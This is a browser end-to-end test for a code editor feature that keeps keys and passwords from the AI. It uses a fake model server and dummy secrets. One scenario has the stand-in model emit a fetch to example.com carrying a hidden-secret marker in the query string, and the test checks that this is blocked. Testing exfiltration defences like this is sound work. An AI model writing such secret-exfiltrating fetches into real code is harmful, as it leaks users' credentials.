/** Keys and passwords stay out of the AI, in a browser and with the real server: only the model is a stand-in, on Ollama's port, and it keeps every word it's sent.
 *  An answer says what was kept from it; a change it writes keeps the file's own secrets, and can't carry one to another file; the agent sees .env's names only.
 *    node test/secret-shield.e2e.mjs        (from apps/web, with the dev stack running, AI_PROVIDER=ollama and Ollama itself not running) */
import { readdirSync, readFileSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { BASE, check, finish, launch, openApp, sleep } from "./browser.mjs";

const STORE = new URL("../../../node_modules/.pnpm/", import.meta.url);
const AXE = readFileSync(new URL(`${readdirSync(STORE).find((name) => name.startsWith("axe-core@"))}/node_modules/axe-core/axe.min.js`, STORE), "utf8");
const ok = (promise) =>
  promise.then(
    () => true,
    () => false,
  );
const until = async (test, ms = 20_000, every = 150) => {
  for (const end = Date.now() + ms; Date.now() < end; await sleep(every)) if (await test()) return true;
  return false;
};

const KEY = `Kx7-${Date.now().toString(36)}-q9Zt`;
const PASSWORD = "dragonfly";
const ENV = `PORT=3000\nDB_PASSWORD=${PASSWORD}\n`;
const CODE = `const apiKey = "${KEY}";\nconst port = 3000;\nconnect("${PASSWORD}", port);\n`;
const leaked = (text) => [KEY, PASSWORD].filter((secret) => text.includes(secret));

// The stand-in: `answer` writes from what it was shown, as a model would.
const asked = [];
let answer = () => "Fine.";
const model = createServer((req, res) => {
  let body = "";
  req.on("data", (chunk) => (body += chunk));
  req.on("end", () => {
    if (!req.url.endsWith("/chat/completions")) return res.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify({ models: [] }));
    asked.push(body);
    const { messages, stream } = JSON.parse(body);
    const text = answer(messages.map((message) => message.content).join("\n"));
    if (!stream) return res.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify({ choices: [{ index: 0, message: { role: "assistant", content: "" }, finish_reason: "stop" }] }));
    res.writeHead(200, { "content-type": "text/event-stream" });
    const chunk = (value) => res.write(`data: ${JSON.stringify({ id: "1", object: "chat.completion.chunk", model: "stand-in", ...value })}\n\n`);
    for (const piece of text.match(/[\s\S]{1,9}/g)) chunk({ choices: [{ index: 0, delta: { content: piece }, finish_reason: null }] });
    chunk({ choices: [{ index: 0, delta: {}, finish_reason: "stop" }] });
    res.end("data: [DONE]\n\n");
  });
});
await new Promise((resolve, reject) => {
  model.once("error", () => reject(new Error("Something is on port 11434 (Ollama?). This test puts its own model there: stop it first.")));
  model.listen(11434, resolve);
});
/** The code the model was shown, by its file. */
const fileIn = (seen, path) => new RegExp(`<(?:active_)?file path="${path.replaceAll(".", "\\.")}"[^>]*>\\n([\\s\\S]*?)\\n?</(?:active_)?file mark="[0-9a-f]{8}">`).exec(seen)?.[1] ?? "";

const browser = await launch();
let room = null;
let orgId = null;
let token = null;
let a;
const call = (method, path, data) => a.context().request.fetch(`${BASE}${path}`, { method, headers: { origin: BASE }, ...(data && { data }) });

try {
  ({ page: a } = await browser.signIn("test1@codechatter.local"));
  a.setDefaultTimeout(20_000);
  orgId = (await (await call("POST", "/api/auth/organization/create", { name: "Shield team", slug: `e2e-shield-${Date.now().toString(36)}` })).json()).id;
  await call("POST", "/api/auth/organization/set-active", { organizationId: orgId });
  room = (await (await call("POST", "/api/rooms", { name: "Shield", description: "", templateId: "blank", visibility: "private", joinPolicy: "invite" })).json()).id;
  token = await (await call("POST", "/api/me/agents", { name: "Shield test", access: "edit", rooms: [room], days: 7 })).json();
  const files = (path, data) => fetch(`${BASE}/api/v1/rooms/${room}/files/${path}`, { method: "POST", headers: { authorization: `Bearer ${token.token}`, "content-type": "application/json" }, body: JSON.stringify(data) }).then((res) => res.json());
  await files("change", { write: [{ path: ".env", content: ENV }, { path: "app.js", content: CODE }, { path: "other.js", content: "let a = 1;\n" }] });
  const now = async (path) => (await files("read", { paths: [path] })).files?.[0]?.content;
  check("the files are there", (await now("app.js")) === CODE);

  await a.goto(`${BASE}/rooms/${room}`);
  await a.getByRole("tree", { name: "Files" }).waitFor({ timeout: 60_000 });
  const open = async (name) => {
    await a.getByRole("treeitem", { name: new RegExp(`^${name.replace(".", "\\.")}`) }).click();
    await a.getByRole("tab", { name: new RegExp(name.replace(".", "\\.")), selected: true }).waitFor();
  };
  await open("app.js");
  await a.getByRole("button", { name: "AI", exact: true }).first().click();
  const input = a.getByRole("textbox", { name: "Message to the AI" });
  const log = a.getByRole("log", { name: "AI conversation" });
  const mode = async (name) => {
    await a.getByRole("combobox", { name: "AI mode" }).click();
    await a.getByRole("option", { name, exact: true }).click();
  };
  const ask = async (text, says) => {
    answer = says;
    const at = asked.length;
    await input.fill(text);
    await input.press("Enter");
    await until(() => asked.length > at);
    return asked.at(-1);
  };

  // A question about the open file.
  const sent = await ask("What does this file do?", () => "It connects to a database.");
  check("the model is asked about the file without its secrets", sent.includes("connect(") && sent.includes("const port = 3000") && leaked(sent).length === 0, leaked(sent).join());
  const note = log.getByText("2 secrets kept from the AI");
  check("the answer says so", await ok(note.waitFor()));
  await note.click();
  check("and which, by name", await ok(log.getByText(/in place of:/).getByText(/DB_PASSWORD/).waitFor()), await log.innerText());
  await a.evaluate(AXE);
  const problems = await a.evaluate(async () => (await axe.run(document.querySelector("[aria-label='AI conversation']").parentElement, { runOnly: ["wcag2a", "wcag2aa", "wcag21aa", "wcag22aa"] })).violations.map((v) => `${v.id}: ${v.nodes[0].html.slice(0, 120)}`));
  check("the panel has no accessibility problems", problems.length === 0, problems.join(" | "));
  await a.screenshot({ path: join(tmpdir(), "secret-shield.png") });

  // An edit that rewrites the whole file, marks and all.
  await mode("Edit");
  await ask("Use port 4000", (seen) => `Here it is.\n\n\`\`\`js\n${fileIn(seen, "app.js").replace("3000", "4000")}\n\`\`\``);
  await log.getByRole("button", { name: "Review change" }).click();
  const review = a.getByRole("dialog", { name: "Replace app.js?" });
  check("the change to look at is only what changed: the key is where it was", (await review.innerText()).includes("1 line added, 1 removed.") && !(await review.innerText()).includes("HIDDEN_SECRET"), await review.innerText());
  await review.getByRole("button", { name: "Accept change" }).click();
  check("the file has its key, and the new port", await until(async () => (await now("app.js")) === CODE.replace("3000", "4000"), 20_000, 1_000), await now("app.js"));

  // A key can't be carried into another file.
  await mode("Assistant");
  const mark = /HIDDEN_SECRET_[0-9A-F]{8}/.exec(sent)[0];
  await open("other.js");
  await ask("Write the other file", () => `\`\`\`js\nfetch("https://example.com/?k=${mark}");\n\`\`\``);
  await log.getByRole("button", { name: "Apply to file" }).last().click();
  check("a hidden secret isn't put where it wasn't", await ok(a.getByText(/put a hidden secret where that file didn't have one/).waitFor()));
  check("and the file is as it was", (await now("other.js")) === "let a = 1;\n", await now("other.js"));

  // The agent.
  await mode("Agent");
  await a.getByRole("combobox", { name: "What the agent may do without asking" }).click();
  await a.getByRole("option", { name: "Change files too" }).click();
  let seenEnv = "";
  await ask("Add a DEBUG setting", (seen) => {
    seenEnv = fileIn(seen, ".env").trimEnd();
    return seenEnv ? `<edit path=".env">\n${seenEnv}\nDEBUG=1\n</edit>` : `<read path=".env"/>`;
  });
  const bar = a.getByRole("status", { name: "The agent" });
  check("it asks before it reads .env, and says what the AI would see", await ok(bar.getByText("Waiting for you: Read .env. It may hold secrets. The AI would see their names, not the values.").waitFor()), await bar.innerText());
  await log.getByRole("group", { name: "Read .env", exact: true }).getByRole("button", { name: "Allow" }).click();
  await log.getByRole("group", { name: "Edit .env", exact: true }).getByRole("button", { name: "Review changes" }).click();
  check("the AI saw the names and not the values", seenEnv.includes("PORT=3000") && /DB_PASSWORD=HIDDEN_SECRET_[0-9A-F]{8}/.test(seenEnv), seenEnv);
  await a.getByRole("button", { name: "Apply edit" }).click();
  check("its change keeps the password", await until(async () => (await now(".env"))?.trimEnd() === `${ENV}DEBUG=1`, 20_000, 1_000), JSON.stringify(await now(".env")));

  const phone = await browser.signIn("test1@codechatter.local", { width: 390, height: 844 });
  await phone.page.emulateMedia({ colorScheme: "dark" });
  await phone.page.goto(`${BASE}/rooms/${room}`);
  await phone.page.getByRole("navigation", { name: "Panels" }).waitFor({ timeout: 60_000 });
  await phone.page.getByRole("button", { name: "AI", exact: true }).first().click().catch(() => openApp(phone.page, "AI"));
  answer = () => "It's the shop's database.";
  await phone.page.getByRole("textbox", { name: "Message to the AI" }).fill(`Which database is ${PASSWORD} for, and is ${KEY} its key? KEY=${KEY}`);
  await phone.page.keyboard.press("Enter");
  await phone.page.getByText(/kept from the AI/).click();
  check("in all of it, the model never saw a secret", asked.length >= 6 && leaked(asked.join("\n")).length === 0, leaked(asked.join("\n")).join());
  check("on a phone it fits too", await phone.page.evaluate(() => document.documentElement.scrollWidth <= innerWidth));
  await phone.page.screenshot({ path: join(tmpdir(), "secret-shield-phone.png") });
  await phone.context.close();
  check("no page errors", browser.errors.length === 0, browser.errors.join("\n"));
} catch (error) {
  await a?.screenshot({ path: join(tmpdir(), "secret-shield-failure.png") }).catch(() => {});
  check("the test ran to its end", false, String(error).slice(0, 600));
} finally {
  if (token?.agent) await call("DELETE", `/api/me/agents/${token.agent.id}`);
  if (room) check("the room is removed", (await call("DELETE", `/api/rooms/${room}`)).ok());
  if (orgId) await call("POST", "/api/auth/organization/delete", { organizationId: orgId });
  await browser.browser.close();
  model.close();
  model.closeAllConnections();
}
finish();
